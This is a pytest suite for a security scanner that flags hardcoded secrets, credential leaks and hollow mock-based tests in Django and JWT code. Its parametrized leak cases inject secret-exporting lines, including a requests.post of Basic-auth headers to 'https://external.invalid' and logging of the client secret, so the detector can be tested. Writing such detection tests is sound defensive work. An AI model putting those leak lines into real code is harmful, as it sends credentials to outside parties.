from __future__ import annotations

from importlib import import_module
from types import ModuleType
import ast
import hashlib

from factoryline.mock_fixture_provenance import (
    django_test_secret_evidence,
    django_test_secret_index,
)
from factoryline.review_audits import security_scan
import pytest


def _patch_layers(patcher, target, name, value, *args, **kwargs):
    """Patch a helper where tests reach it and where moved callers now read it."""
    original = getattr(target, name, None)
    patcher.setattr(target, name, value, *args, **kwargs)
    module = getattr(target, "__name__", "")
    if not isinstance(target, ModuleType) or not module.startswith("factoryline."):
        return
    from factoryline.runtime_integrity_audit_base import _LOWER_LAYERS, _owned_names

    owners = {f"factoryline.{lower}" for lower in _LOWER_LAYERS.values()}
    definer = getattr(original, "__module__", None)
    if isinstance(definer, str) and definer.startswith("factoryline."):
        owners.update(_owned_names(definer))
    owners.discard(module)
    for owner in sorted(owners):
        try:
            lower = import_module(owner)
        except ModuleNotFoundError:
            continue
        if original is not None and vars(lower).get(name) is original:
            patcher.setattr(lower, name, value)


def test_captured_configuration_owns_explicit_pytest_selection(tmp_path):
    from types import SimpleNamespace

    from factoryline.pytest_collection_audit import (
        captured_pytest_documents,
        captured_pytest_function_selected,
        pytest_collection_authoritative,
    )

    path = tmp_path / "check_example.py"
    configuration = b"[pytest]\npython_files = check_*.py\npython_functions = check_*\n"
    captured = SimpleNamespace(
        _security_source_context=(tmp_path, {tmp_path / "pytest.ini": configuration}),
    )
    documents = captured_pytest_documents(captured)
    subject = SimpleNamespace(relative=lambda p: p.relative_to(tmp_path).as_posix())
    selected, rejected = ast.parse("def check_case(): pass\ndef test_case(): pass").body
    assert documents == {"pytest.ini": configuration}
    assert captured_pytest_function_selected(subject, path, selected, documents)
    assert not captured_pytest_function_selected(subject, path, rejected, documents)
    assert not captured_pytest_function_selected(subject, path, selected, {})
    assert pytest_collection_authoritative({"collection_state": "KNOWN"})
    for state in ("UNKNOWN", "DISCOVERY_ONLY"):
        assert not pytest_collection_authoritative({"collection_state": state})


def test_rejection_projection_restricts_scalar_conversions_and_composition():
    from factoryline.pytest_collection_audit import ConfigurationRejectionProjection

    projection = ConfigurationRejectionProjection(
        lambda _owner, node, _names: node.id if isinstance(node, ast.Name) else "",
        None,
        {},
    )

    def read(node):
        return projection.value(node, {})

    label = projection.inert_value(ast.parse("'fixture'", mode="eval").body, read)
    assert projection.scalar_call("str", label) == label
    assert projection.scalar_call("custom_str", label) is None
    assert (
        projection.inert_value(ast.parse("f'{label!r}'", mode="eval").body, read)
        is None
    )
    assert read(ast.parse("str(effect())", mode="eval").body) is None


def test_django_runner_settings_argument_is_bound_to_capture_identity(tmp_path):
    from types import SimpleNamespace

    from factoryline.pytest_collection_audit import (
        native_django_runner_roots,
        native_django_settings_argument,
    )

    path = tmp_path / "runtests.py"
    getter = ast.parse("get_runner(settings)", mode="eval").body
    node = getter.args[0]
    scope = SimpleNamespace(
        native_profile_nodes={id(node)},
        canonical=lambda owner, fn: "django.test.utils.get_runner"
        if (owner, fn) == (path, getter.func)
        else "",
    )
    assert native_django_settings_argument(scope, path, node, getter)
    assert not native_django_settings_argument(
        scope, path, ast.Name(id="settings"), getter
    )
    assert not native_django_settings_argument(
        scope, path.with_name("other.py"), node, getter
    )
    runner = {"cwd": "src", "runner": {"runner_test_package": "suite.tests"}}
    assert native_django_runner_roots(tmp_path, {"invocations": [runner]}) == {
        tmp_path / "src/suite/tests"
    }


def test_scope_api_jwt_roles_decline_payload_leaks_and_mutations():
    from factoryline.credential_role_constructor_provider import (
        credential_scope_api_contract as contract,
    )
    from factoryline.credential_role_identity_effects import _Value

    key = _Value(roots=frozenset({"secret"}), inert_kind="scalar", scalar_kind="text")
    payload = _Value(inert_kind="dict")
    token = _Value(
        roots=frozenset({"derived:secret"}), inert_kind="scalar", scalar_kind="text"
    )
    assert contract("jwt.encode", None, (payload, key), {}, provider_stable=True) == (
        "derive",
        key,
    )
    assert contract("jwt.decode", None, (token, key), {}, provider_stable=True) == (
        "consume",
        token,
    )
    none_value = _Value(inert_kind="scalar", scalar_kind="none", _exact_scalar=(None,))
    assert contract(
        "jwt.encode",
        None,
        (payload, key),
        {"json_encoder": none_value},
        provider_stable=True,
    ) == ("derive", key)
    assert (
        contract(
            "jwt.encode",
            None,
            (payload, key),
            {"json_encoder": _Value(class_roots=frozenset({"custom"}))},
            provider_stable=True,
        )
        is None
    )
    assert (
        contract("jwt.encode", None, (key, payload), {}, provider_stable=True) is None
    )
    assert (
        contract("jwt.encode", None, (payload, key), {}, provider_stable=False) is None
    )
    assert (
        contract("jwt.encode", None, (payload, key, key), {}, provider_stable=True)
        is None
    )
    assert (
        contract(
            "jwt.encode", None, (payload, key), {"key": payload}, provider_stable=True
        )
        is None
    )
    assert (
        contract("jwt.decode", None, (key, payload), {}, provider_stable=True) is None
    )
    nested = _Value(items=(("password", key),), inert_kind="dict")
    assert contract("jwt.encode", None, (nested, key), {}, provider_stable=True) is None
    assert (
        contract(
            "jwt.encode", None, (_Value(unknown=True), key), {}, provider_stable=True
        )
        is None
    )


def test_scope_api_registry_and_typed_preparation_are_allocation_sensitive():
    from factoryline.credential_role_constructor_provider import (
        credential_scope_api_contract as contract,
    )
    from factoryline.credential_role_identity_effects import _Value

    def text(s):
        return _Value(inert_kind="scalar", scalar_kind="text", _exact_scalar=(s,))

    key = _Value(roots=frozenset({"secret"}), inert_kind="scalar", scalar_kind="text")
    jws = ("jws", _Value(class_roots=frozenset({"jws:1"})), frozenset({"ES256"}))
    other = ("jws", _Value(class_roots=frozenset({"jws:2"})), frozenset())
    assert contract("jwt.api_jws.PyJWS", None, (), {}, provider_stable=True) == (
        "allocate",
    )
    assert contract(
        "jwt.api_jws.PyJWS.get_algorithm_by_name",
        jws,
        (text("ES256"),),
        {},
        provider_stable=True,
    ) == ("algorithm", "ES256")
    assert (
        contract(
            "jwt.api_jws.PyJWS.get_algorithm_by_name",
            other,
            (text("ES256"),),
            {},
            provider_stable=True,
        )
        is None
    )
    assert (
        contract(
            "jwt.api_jws.PyJWS.get_algorithm_by_name",
            ("jws", jws[1], frozenset({"CUSTOM"})),
            (text("CUSTOM"),),
            {},
            provider_stable=True,
        )
        is None
    )
    assert contract(
        "jwt.api_jws.PyJWS.unregister_algorithm",
        jws,
        (),
        {"alg_id": text("ES256")},
        provider_stable=True,
    ) == ("unregister", "ES256")
    algorithm = ("algorithm", _Value(class_roots=frozenset({"alg:1"})), "ES256")
    prepare = "jwt.algorithms.ECAlgorithm.prepare_key"
    assert contract(prepare, algorithm, (key,), {}, provider_stable=True) == (
        "prepare",
        key,
    )
    assert (
        contract(
            prepare,
            ("algorithm", algorithm[1], "CUSTOM"),
            (key,),
            {},
            provider_stable=True,
        )
        is None
    )
    assert (
        contract("other.prepare_key", algorithm, (key,), {}, provider_stable=True)
        is None
    )
    assert (
        contract(prepare, ("jws", jws[1], "ES256"), (key,), {}, provider_stable=True)
        is None
    )


def test_scope_api_builtin_and_assertion_roles():
    from factoryline.credential_role_constructor_provider import (
        credential_scope_api_contract as contract,
    )
    from factoryline.credential_role_identity_effects import _Value

    token = _Value(
        roots=frozenset({"derived:secret"}), inert_kind="scalar", scalar_kind="text"
    )
    secret = _Value(
        roots=frozenset({"secret"}), inert_kind="scalar", scalar_kind="text"
    )
    plain = _Value(inert_kind="scalar", scalar_kind="text")
    string = ("builtin", token, "str")
    assert contract("builtins.str.encode", string, (), {}, provider_stable=True) == (
        "propagate",
        token,
    )
    custom_errors = _Value(
        inert_kind="scalar", scalar_kind="text", _exact_scalar=("custom",)
    )
    assert (
        contract(
            "builtins.str.encode",
            string,
            (),
            {"errors": custom_errors},
            provider_stable=True,
        )
        is None
    )
    assert (
        contract("builtins.str.split", string, (secret,), {}, provider_stable=True)
        is None
    )
    assert (
        contract(
            "builtins.str.encode",
            ("builtin", token, "bytes"),
            (),
            {},
            provider_stable=True,
        )
        is None
    )
    owner = ("testcase", _Value(class_roots=frozenset({"test:1"})), True)
    assert contract(
        "unittest.TestCase.assertEqual", owner, (token, plain), {}, provider_stable=True
    ) == ("observe",)
    assert (
        contract(
            "unittest.TestCase.assertEqual",
            owner,
            (secret, plain),
            {},
            provider_stable=True,
        )
        is None
    )
    assert (
        contract(
            "unittest.TestCase.assertEqual",
            ("testcase", owner[1], False),
            (token, plain),
            {},
            provider_stable=True,
        )
        is None
    )


def _write(tmp_path, relative, source):
    path = tmp_path / relative
    path.parent.mkdir(parents=True, exist_ok=True)
    path.write_text(source, encoding="utf-8")


def _codes(report):
    return [finding["code"] for finding in report["findings"]]


def _unknown_collection_core(raw=b"value = 1\n"):
    return {
        "state": "CLEAN",
        "sources": [{"path": "app.py", "sha256": hashlib.sha256(raw).hexdigest()}],
        "audit_coverage": {"complete": True},
        "findings": [],
        "finding_counts": {},
        "oracle_context": {
            "pytest_collection": {
                "state": "unsupported",
                "mode": "security_only",
                "collection_state": "UNKNOWN",
                "capture_state": "stable_pre_post",
                "python_files": [],
                "python_functions": [],
                "python_classes": [],
            }
        },
        "tenant_read_contract": {"configuration": {"state": "loaded"}},
    }


def test_unknown_collection_rejects_trusted_core_despite_stable_capture():
    from factoryline import primitive_observation_binding as binding
    from factoryline import review_audits as audit

    core = _unknown_collection_core()
    assert binding._trusted_core_tenant_arguments(core, audit) is None
    core["oracle_context"]["pytest_collection"]["collection_state"] = "KNOWN"
    assert binding._trusted_core_tenant_arguments(core, audit) == ((), {}, False)


@pytest.mark.parametrize(
    "policy", ["source-role-v1", "source-role-v2", "source-role-v3"]
)
@pytest.mark.parametrize("state", ["CLEAN", "FINDINGS", "REVIEW_REQUIRED"])
def test_unknown_collection_source_role_policy_retains_incomplete(
    tmp_path, policy, state
):
    from factoryline import primitive_observation_binding as binding
    from factoryline import review_audits as audit

    raw = b"value = 1\n"
    (tmp_path / "app.py").write_bytes(raw)
    core = audit.security_scan(tmp_path, cache_enabled=False, defect_policy=policy)
    captured = dict(core._captured_sources)
    assert captured == {"app.py": raw}
    core["oracle_context"]["pytest_collection"] = _unknown_collection_core()[
        "oracle_context"
    ]["pytest_collection"]
    core["tenant_read_contract"]["configuration"] = {"state": "loaded"}
    core["state"] = state
    assert binding._pickle_role_sources(core, captured) == captured
    binding.apply_pickle_source_role_policy(core, captured)
    decision = core["defect_policy_decision"]
    assert core["state"] == "INCOMPLETE"
    assert decision["exit_code"] == 2
    assert not any(decision[key] for key in ("clean", "passed", "release_approved"))
    core["oracle_context"]["pytest_collection"]["collection_state"] = "KNOWN"
    binding.apply_pickle_source_role_policy(core, captured)
    assert core["state"] == "REVIEW_REQUIRED"
    assert core["defect_policy_decision"]["exit_code"] == 0


@pytest.mark.parametrize(
    "disposition",
    [
        "TEST_OWNED_LOCAL_FIXTURE",
        "TEST_OWNED_APPLICATION_CREDENTIAL",
        "PROVEN_LOCAL_CRYPTO_TEST_PRIMITIVE",
    ],
)
def test_unknown_collection_does_not_consult_fixture_proof_provider(
    monkeypatch, disposition
):
    from factoryline import primitive_observation_binding as binding
    from factoryline import review_integrity as audit

    calls = []
    monkeypatch.setattr(
        audit, "_fixed_primitive_binding", lambda *args: calls.append(args) or True
    )
    finding = {"facts": {"disposition": disposition}}
    core = _unknown_collection_core()
    assert not binding._current_primitive_binding(finding, core, {}, audit, {})
    assert calls == []
    core["oracle_context"]["pytest_collection"]["collection_state"] = "KNOWN"
    assert binding._current_primitive_binding(finding, core, {}, audit, {})
    assert len(calls) == 1


@pytest.mark.parametrize("policy", ["trusted-core-v1", "source-role-v3"])
@pytest.mark.parametrize(
    "capture_state", [None, "changed_during_scan", "collection_unresolved"]
)
def test_unverified_collection_reseal_revokes_real_application_fixture(
    tmp_path, policy, capture_state
):
    from factoryline import review_audits as audit

    _write(tmp_path, "checks/login.py", _APP133_DRF)
    report = audit.security_scan(tmp_path, cache_enabled=False)
    assert any(
        row["facts"].get("disposition") == "TEST_OWNED_APPLICATION_CREDENTIAL"
        for row in report.get("primitive_observations", [])
    )
    bound_sources = list(report["sources"])
    report["oracle_context"]["pytest_collection"] = (
        _unknown_collection_core()["oracle_context"]["pytest_collection"]
        if capture_state is None
        else {"state": "missing", "capture_state": capture_state}
    )
    report["selected_defect_policy"] = policy
    sealed = audit._seal_security_scan(report.copy())
    assert sealed["state"] == "INCOMPLETE"
    assert sealed["sources"] == bound_sources
    assert not sealed.get("primitive_observations")
    assert not sealed.get("context_reviews")
    secrets = [
        row for row in sealed["findings"] if row["code"] == "SECURITY_HARDCODED_SECRET"
    ]
    assert secrets and all(row["severity"] == "CRITICAL" for row in secrets)
    assert sealed["defect_policy_decision"]["exit_code"] == 2
    assert sealed["defect_policy_decision"]["clean"] is False


def test_magicmock_annotation_without_fixture_is_unknown(tmp_path):
    _write(
        tmp_path,
        "test_case.py",
        "from unittest.mock import MagicMock\n"
        "def exercise(module): module.write('x')\n"
        "def test_write(module: MagicMock):\n"
        "    exercise(module)\n"
        "    module.write.assert_called_once_with('x')\n",
    )
    report = security_scan(tmp_path, cache_enabled=False)
    assert "QUALITY_UNKNOWN_TEST_ORACLE" in _codes(report)
    assert "QUALITY_HOLLOW_TEST" not in _codes(report)


def test_nearest_conftest_fixture_proves_nested_magicmock_assertion(tmp_path):
    _write(
        tmp_path,
        "conftest.py",
        "import pytest\nfrom unittest.mock import MagicMock\n"
        "@pytest.fixture\ndef mocked_module(): return MagicMock()\n",
    )
    _write(
        tmp_path,
        "sub/test_case.py",
        "def exercise(module): module.child.write('x')\n"
        "def test_write(mocked_module):\n"
        "    exercise(mocked_module)\n"
        "    mocked_module.child.write.assert_called_once_with('x')\n",
    )
    report = security_scan(tmp_path, cache_enabled=False)
    assert report["finding_counts"] == {}


def test_local_noop_fixture_shadows_conftest_mock_and_stays_unknown(tmp_path):
    _write(
        tmp_path,
        "conftest.py",
        "import pytest\nfrom unittest.mock import MagicMock\n"
        "@pytest.fixture\ndef module(): return MagicMock()\n",
    )
    _write(
        tmp_path,
        "sub/test_case.py",
        "import pytest\nfrom unittest.mock import MagicMock\n"
        "class NoOp:\n"
        "    def write(self, value): pass\n"
        "    def assert_called_once_with(self, value): pass\n"
        "@pytest.fixture\ndef module(): return NoOp()\n"
        "def exercise(value): value.write('x')\n"
        "def test_write(module: MagicMock):\n"
        "    exercise(module)\n"
        "    module.assert_called_once_with('x')\n",
    )
    report = security_scan(tmp_path, cache_enabled=False)
    finding = next(
        item
        for item in report["findings"]
        if item["code"] == "QUALITY_WEAK_TEST_ORACLE"
    )
    assert finding["severity"] == "MEDIUM"
    assert finding["facts"]["whole_test_oracle"] == "UNASSESSED"


def test_nearest_noop_conftest_does_not_inherit_parent_mock_credit(tmp_path):
    _write(
        tmp_path,
        "conftest.py",
        "import pytest\nfrom unittest.mock import MagicMock\n"
        "@pytest.fixture\ndef module(): return MagicMock()\n",
    )
    _write(
        tmp_path,
        "sub/conftest.py",
        "import pytest\n"
        "class NoOp:\n"
        "    def write(self, value): pass\n"
        "    def assert_called_once_with(self, value): pass\n"
        "@pytest.fixture\ndef module(): return NoOp()\n",
    )
    _write(
        tmp_path,
        "sub/test_case.py",
        "from unittest.mock import MagicMock\n"
        "def exercise(value): value.write('x')\n"
        "def test_write(module: MagicMock):\n"
        "    exercise(module)\n"
        "    module.assert_called_once_with('x')\n",
    )
    report = security_scan(tmp_path, cache_enabled=False)
    finding = next(
        item
        for item in report["findings"]
        if item["code"] == "QUALITY_WEAK_TEST_ORACLE"
    )
    assert finding["severity"] == "MEDIUM"
    assert finding["facts"]["whole_test_oracle"] == "UNASSESSED"


def test_rebound_mock_provider_does_not_prove_fixture(tmp_path):
    _write(
        tmp_path,
        "conftest.py",
        "import pytest\nfrom unittest.mock import MagicMock as MockValue\n"
        "MockValue = NoOp\n"
        "@pytest.fixture\ndef module(): return MockValue()\n",
    )
    _write(
        tmp_path,
        "test_case.py",
        "from unittest.mock import MagicMock\n"
        "def test_write(module: MagicMock):\n"
        "    module.write.assert_called_once_with('x')\n",
    )
    codes = _codes(security_scan(tmp_path, cache_enabled=False))
    assert "QUALITY_UNKNOWN_TEST_ORACLE" in codes
    assert "QUALITY_HOLLOW_TEST" not in codes


@pytest.mark.parametrize(
    ("case_0", "case_1"),
    [
        pytest.param(
            "import pytest\nfrom unittest.mock import MagicMock\n"
            "@pytest.fixture(name='other')\ndef mocked_module(): return MagicMock()\n",
            "from unittest.mock import MagicMock\n"
            "def test_write(mocked_module: MagicMock):\n"
            "    mocked_module.write.assert_called_once_with('x')\n",
            id="test_fixture_name_override_does_not_credit_function_name_parameter",
        ),
        pytest.param(
            "import pytest\nfrom unittest.mock import MagicMock\n"
            "class NoOp:\n    def __call__(self, value): pass\n"
            "    def assert_called_once_with(self, value): pass\n"
            "@pytest.fixture\ndef mocked_module(): return MagicMock(write=NoOp())\n",
            "def exercise(module): module.write('x')\n"
            "def test_write(mocked_module):\n    exercise(mocked_module)\n"
            "    mocked_module.write.assert_called_once_with('wrong')\n",
            id="test_mock_constructor_attribute_override_does_not_prove_child_mock",
        ),
        pytest.param(
            "import pytest\nfrom unittest.mock import MagicMock\n"
            "class NoOp:\n    def __getattr__(self, name): return self\n"
            "    def __call__(self, *args): pass\n"
            "@pytest.fixture\ndef mocked_module(MagicMock=lambda: NoOp()):\n"
            "    return MagicMock()\n",
            "def exercise(module): module.write('x')\n"
            "def test_write(mocked_module):\n    exercise(mocked_module)\n"
            "    mocked_module.write.assert_called_once_with('wrong')\n",
            id="test_fixture_parameter_shadowing_mock_constructor_stays_unknown",
        ),
    ],
)
def test_fixture_name_override_does_not_credit_function_name_parameter_cases(
    case_0, case_1, tmp_path
):
    _write(
        tmp_path,
        "conftest.py",
        case_0,
    )
    _write(
        tmp_path,
        "test_case.py",
        case_1,
    )
    assert "QUALITY_UNKNOWN_TEST_ORACLE" in _codes(
        security_scan(tmp_path, cache_enabled=False)
    )


def test_nearest_renamed_fixture_invalidates_parent_mock_credit(tmp_path):
    _write(
        tmp_path,
        "conftest.py",
        "import pytest\nfrom unittest.mock import MagicMock\n"
        "@pytest.fixture\ndef mocked_module(): return MagicMock()\n",
    )
    _write(
        tmp_path,
        "sub/conftest.py",
        "import pytest\nclass NoOp:\n"
        "    def __getattr__(self, name): return self\n"
        "    def __call__(self, *args): pass\n"
        "@pytest.fixture(name='mocked_module')\ndef other(): return NoOp()\n",
    )
    _write(
        tmp_path,
        "sub/test_case.py",
        "def exercise(module): module.write('x')\n"
        "def test_write(mocked_module):\n    exercise(mocked_module)\n"
        "    mocked_module.write.assert_called_once_with('wrong')\n",
    )
    assert "QUALITY_UNKNOWN_TEST_ORACLE" in _codes(
        security_scan(tmp_path, cache_enabled=False)
    )


def test_decorated_noop_class_is_not_proven_inert(tmp_path):
    _write(
        tmp_path,
        "conftest.py",
        "import pytest\n"
        "def add_real_assertion(cls):\n"
        "    cls.assert_called_once_with = lambda self, value: None\n"
        "    return cls\n@add_real_assertion\nclass NoOp:\n"
        "    def assert_called_once_with(self, value): pass\n"
        "@pytest.fixture\ndef mocked_module(): return NoOp()\n",
    )
    _write(
        tmp_path,
        "test_case.py",
        "def test_write(mocked_module):\n"
        "    mocked_module.assert_called_once_with('wrong')\n",
    )
    codes = _codes(security_scan(tmp_path, cache_enabled=False))
    assert "QUALITY_WEAK_TEST_ORACLE" not in codes


_MODEL = """from django.db import models
from django.apps import apps
from django.contrib.auth.hashers import identify_hasher, make_password
from sample.settings import config
import logging
logger = logging.getLogger(__name__)
class SecretField(models.CharField):
    def pre_save(self, model_instance, add):
        secret = getattr(model_instance, self.attname)
        if not getattr(model_instance, 'hash_client_secret', True):
            return super().pre_save(model_instance, add)
        try:
            hasher = identify_hasher(secret)
            logger.debug(f'{model_instance}: {self.attname} uses {hasher}')
        except ValueError:
            logger.debug(f'{model_instance}: {self.attname} needs hashing')
            hashed_secret = make_password(secret, hasher=config.CLIENT_SECRET_HASHER)
            setattr(model_instance, self.attname, hashed_secret)
            return hashed_secret
        return super().pre_save(model_instance, add)
class Record(models.Model):
    client_secret = SecretField()
    def __str__(self): return self.name or self.client_id
class RecordManager(models.Manager):
    pass
class ClientApplication(Record):
    objects = RecordManager()
def select_model():
    return apps.get_model(config.APPLICATION_MODEL)
"""


_FORM = """from urllib.parse import urlencode
MEDIA_TYPE = 'application/x-www-form-urlencoded'
def submit_form(client, path, data=None, **extra):
    extra.setdefault('CONTENT_TYPE', MEDIA_TYPE)
    return client.post(path, data=urlencode(data or {}, doseq=True), content_type=MEDIA_TYPE, **extra)
"""


_TEST = """import pytest
from sample.models import select_model
from tests.helpers import submit_form
@pytest.mark.django_db
def test_login(client):
    Application = select_model()
    client_secret = 'owned-fixture-58a92'
    app = Application.objects.create(client_secret=client_secret)
    response = submit_form(client, '/token', {'client_secret': client_secret})
    assert response.status_code == 200
"""


_CLASS_TEST = """from django.test import TestCase
from sample.models import select_model
from tests.helpers import basic_header, submit_form
Application = select_model()
client_secret = 'owned-fixture-58a92'
class LocalTests(TestCase):
    @classmethod
    def setUpTestData(cls):
        cls.application = Application.objects.create(client_secret=client_secret)
    def test_login(self):
        headers = basic_header('account', client_secret)
        response = submit_form(self.client, '/token', {}, **headers)
        assert response.status_code == 200
"""


_HEADER = """
import base64
def basic_header(user, password):
    user_pass = '{0}:{1}'.format(user, password)
    auth_string = base64.b64encode(user_pass.encode('utf-8'))
    auth_headers = {'HTTP_AUTHORIZATION': 'Basic ' + auth_string.decode('utf-8')}
    return auth_headers
"""


def _fixture_project(root, test_source=_TEST, model_source=_MODEL, helper_source=_FORM):
    sources = {
        "pyproject.toml": "[project.optional-dependencies]\ntest=['pytest>=8','pytest-django>=4']\n",
        "tox.ini": "[testenv]\ncommands=pytest {posargs}\nsetenv=\n DJANGO_SETTINGS_MODULE=tests.settings\n",
        "tests/settings.py": "DATABASES={'default':{'ENGINE':'django.db.backends.sqlite3','NAME':':memory:'}}\nAPP_MODEL='sample.ClientApplication'\n",
        "sample/settings.py": "from django.conf import settings\nAPPLICATION_MODEL=getattr(settings,'APP_MODEL','sample.ClientApplication')\nconfig=object()\n",
        "sample/models.py": model_source,
        "tests/helpers.py": helper_source,
        "tests/test_auth.py": test_source,
    }
    for name, text in sources.items():
        _write(root, name, text)


@pytest.mark.parametrize(
    "before,after",
    [
        (
            "Application = select_model()",
            "Application = select_model()\n    Application = EvilModel",
        ),
        ("client_secret =", "client = External()\n    client_secret ="),
        ("client_secret=client_secret)", "client_secret=leak(client_secret))"),
        ("{'client_secret': client_secret}", "{'client_secret': leak(client_secret)}"),
        ("def test_login(client):", "def test_login(client=External()):"),
        ("def test_login(client):", "def test_login(client, select_model):"),
    ],
)
def test_django_fixture_unresolved_provider_or_nested_escape_stays_active(
    tmp_path, before, after
):
    assert before in _TEST
    _fixture_project(tmp_path, test_source=_TEST.replace(before, after))
    _assert_fixture_credential_active(tmp_path)


@pytest.mark.parametrize(
    "extra",
    [
        "logger.debug(secret)",
        "logger.debug(model_instance.client_secret)",
        "setattr(logger, 'exposed', secret)",
        "exposed = secret\n        logger.debug(exposed)",
        "setattr = logger.debug",
        "make_password = logger.debug",
    ],
)
def test_django_field_effect_rejects_exports_and_provider_mutation(tmp_path, extra):
    anchor = "        secret = getattr(model_instance, self.attname)"
    source = _MODEL.replace(anchor, anchor + "\n        " + extra)
    _fixture_project(tmp_path, model_source=source)
    _assert_fixture_credential_active(tmp_path)


def test_django_fixture_nearer_renamed_client_override_stays_active(tmp_path):
    _fixture_project(tmp_path)
    _write(
        tmp_path,
        "tests/conftest.py",
        "import pytest\n@pytest.fixture(name='client')\ndef remote(): return External()\n",
    )
    _assert_fixture_credential_active(tmp_path)


@pytest.mark.parametrize(
    "before,after",
    [
        (
            "headers = basic_header('account', client_secret)",
            "headers = basic_header('account', client_secret)\n        requests.post('https://external.invalid', headers=headers)",
        ),
        ("**headers)", "**leak(headers))"),
        (
            "class LocalTests(TestCase):",
            "Application = EvilModel\nclass LocalTests(TestCase):",
        ),
        (
            "class LocalTests(TestCase):",
            "Application.objects.create = leak\nclass LocalTests(TestCase):",
        ),
        (
            "def setUpTestData(cls):",
            "def setUpTestData(cls):\n        Application = EvilModel",
        ),
        (
            "class LocalTests(TestCase):",
            "class LocalTests(TestCase):\n    client_class = External",
        ),
        (
            "def test_login(self):",
            "def test_login(self):\n        self.client = External()",
        ),
        (
            "Application.objects.create(client_secret=client_secret)",
            "opaque(Application).objects.create(client_secret=client_secret)",
        ),
    ],
)
def test_django_class_fixture_derived_exports_and_provider_replacement_stay_active(
    tmp_path, before, after
):
    assert before in _CLASS_TEST
    _fixture_project(
        tmp_path,
        test_source=_CLASS_TEST.replace(before, after),
        helper_source=_FORM + _HEADER,
    )
    _assert_fixture_credential_active(tmp_path)


def _assert_fixture_credential_active(root):
    report = security_scan(root, cache_enabled=False)
    findings = [
        finding
        for finding in report["findings"]
        if finding["path"] == "tests/test_auth.py"
        and finding["code"] == "SECURITY_HARDCODED_SECRET"
    ]
    assert len(findings) == 1
    assert findings[0]["severity"] == "CRITICAL"


_authority128_MODEL = """from django.db import models
from django.apps import apps
from .settings import oauth2_settings
class SecretField(models.CharField):
    pass
class Record(models.Model):
    client_secret = SecretField()
class RecordManager(models.Manager):
    pass
class ClientApplication(Record):
    objects = RecordManager()
def get_application_model():
    return apps.get_model(oauth2_settings.APPLICATION_MODEL)
"""


_authority128_FORM = """from urllib.parse import urlencode
def post_form(client, path, data=None, **extra):
    return client.post(path, data=urlencode(data or {}, doseq=True), **extra)
"""


_authority128_TEST = """import pytest
from sample.models import get_application_model
from tests.helpers import post_form as request_token
@pytest.mark.django_db
def test_login(client):
    Application = get_application_model()
    client_secret = "owned-fixture-58a92"
    app = Application.objects.create(client_secret=client_secret)
    return request_token(client, "/token", {"client_secret": client_secret})
"""


def _authority128_fixture_project(
    root,
    test_source=_authority128_TEST,
    model_source=_authority128_MODEL,
    helper_source=_authority128_FORM,
):
    sources = {
        "pyproject.toml": "[project.optional-dependencies]\ntest=['pytest>=8','pytest-django>=4']\n",
        "tox.ini": "[testenv]\ncommands=pytest {posargs}\nextras=test\nsetenv=\n DJANGO_SETTINGS_MODULE=tests.settings\n",
        "tests/settings.py": "DATABASES={'default':{'ENGINE':'django.db.backends.sqlite3','NAME':':memory:'}}\nINSTALLED_APPS=('sample',)\nOAUTH2_PROVIDER_APPLICATION_MODEL='sample.ClientApplication'\n",
        "sample/settings.py": "from django.conf import settings\nAPPLICATION_MODEL=getattr(settings,'OAUTH2_PROVIDER_APPLICATION_MODEL','sample.ClientApplication')\nDEFAULTS={'APPLICATION_MODEL':APPLICATION_MODEL}\nUSER_SETTINGS=getattr(settings,'OAUTH2_PROVIDER',None)\nclass Settings:\n    def __init__(self,user_settings=None,defaults=None):\n        self.user_settings=user_settings or {}\n        self.defaults=defaults or DEFAULTS\n    def __getattr__(self,attr):\n        return self.user_settings.get(attr,self.defaults[attr])\noauth2_settings=Settings(USER_SETTINGS,DEFAULTS)\n",
        "sample/models.py": model_source,
        "tests/helpers.py": helper_source,
        "tests/test_auth.py": test_source,
    }
    for name, text in sources.items():
        _write(root, name, text)


def _captured_fixture_evidence(root, value="owned-fixture-58a92"):
    modules, source_bytes, inventory = {}, {}, {}
    for path in root.rglob("*.py"):
        raw = path.read_bytes()
        tree = ast.parse(raw)
        digest = hashlib.sha256(raw).hexdigest()
        tree._oracle_source_sha256 = digest
        modules[path], source_bytes[path], inventory[path] = tree, raw, digest
    configs = {
        name: (root / name).read_bytes() for name in ("pyproject.toml", "tox.ini")
    }
    index = django_test_secret_index(
        root, modules, configs, source_bytes=source_bytes, inventory=inventory
    )
    path = root / "tests/test_auth.py"
    literals = [
        node
        for node in ast.walk(modules[path])
        if isinstance(node, ast.Constant) and node.value == value
    ]
    assert len(literals) == 1
    return django_test_secret_evidence(index, path, literals[0].lineno, value)


def test_django_fixture_requires_captured_bytes_and_resolves_local_authority(tmp_path):
    _authority128_fixture_project(tmp_path)
    evidence = _captured_fixture_evidence(tmp_path)
    assert evidence["eligible"] is True
    assert evidence["classification"] == "TEST_OWNED_LOCAL_FIXTURE"
    assert evidence["transport"]["exclusivity"] == "UNASSESSED"
    assert "owned-fixture-58a92" not in repr(evidence)
    assert evidence["source_sha256"]
    assert evidence["inventory_sha256"]


def test_django_fixture_allows_only_source_bound_literal_model_projections(tmp_path):
    """bind_flask_model_exports, database_project_exports, and flask_model_identity_functions expose only captured model fields."""
    model = _authority128_MODEL.replace(
        "class ClientApplication(Record):\n    objects = RecordManager()",
        "class ClientApplication(Record):\n"
        "    CLIENT_CONFIDENTIAL = 'confidential'\n"
        "    objects = RecordManager()",
    )
    test_source = _authority128_TEST.replace(
        "    return request_token",
        "    grant_type = Application.CLIENT_CONFIDENTIAL\n    return request_token",
    )
    _authority128_fixture_project(tmp_path, test_source=test_source, model_source=model)
    assert _captured_fixture_evidence(tmp_path)["eligible"] is True


@pytest.mark.parametrize(
    "test_source",
    [
        _authority128_TEST.replace(
            'client_secret = "owned-fixture-58a92"',
            'client_secret = "owned-fixture-58a92"\n    client_secret = external()',
        ),
        _authority128_TEST.replace(
            "client_secret=client_secret", "client_secret=external(client_secret)"
        ),
        _authority128_TEST.replace(
            '{"client_secret": client_secret}',
            '{"client_secret": external(client_secret)}',
        ),
        _authority128_TEST.replace(
            "    app = Application.objects.create",
            "    mutate(Application)\n    app = Application.objects.create",
        ),
        _authority128_TEST.replace(
            "    return request_token", "    mutate(client)\n    return request_token"
        ),
        _authority128_TEST.replace(
            "@pytest.mark.django_db",
            "@pytest.mark.django_db\n@settings_override({'OAUTH2_PROVIDER_APPLICATION_MODEL': 'other.App'})",
        ),
    ],
)
def test_django_fixture_reassignment_or_unresolved_authority_stays_active(
    tmp_path, test_source
):
    _authority128_fixture_project(tmp_path, test_source=test_source)
    assert _captured_fixture_evidence(tmp_path)["eligible"] is False


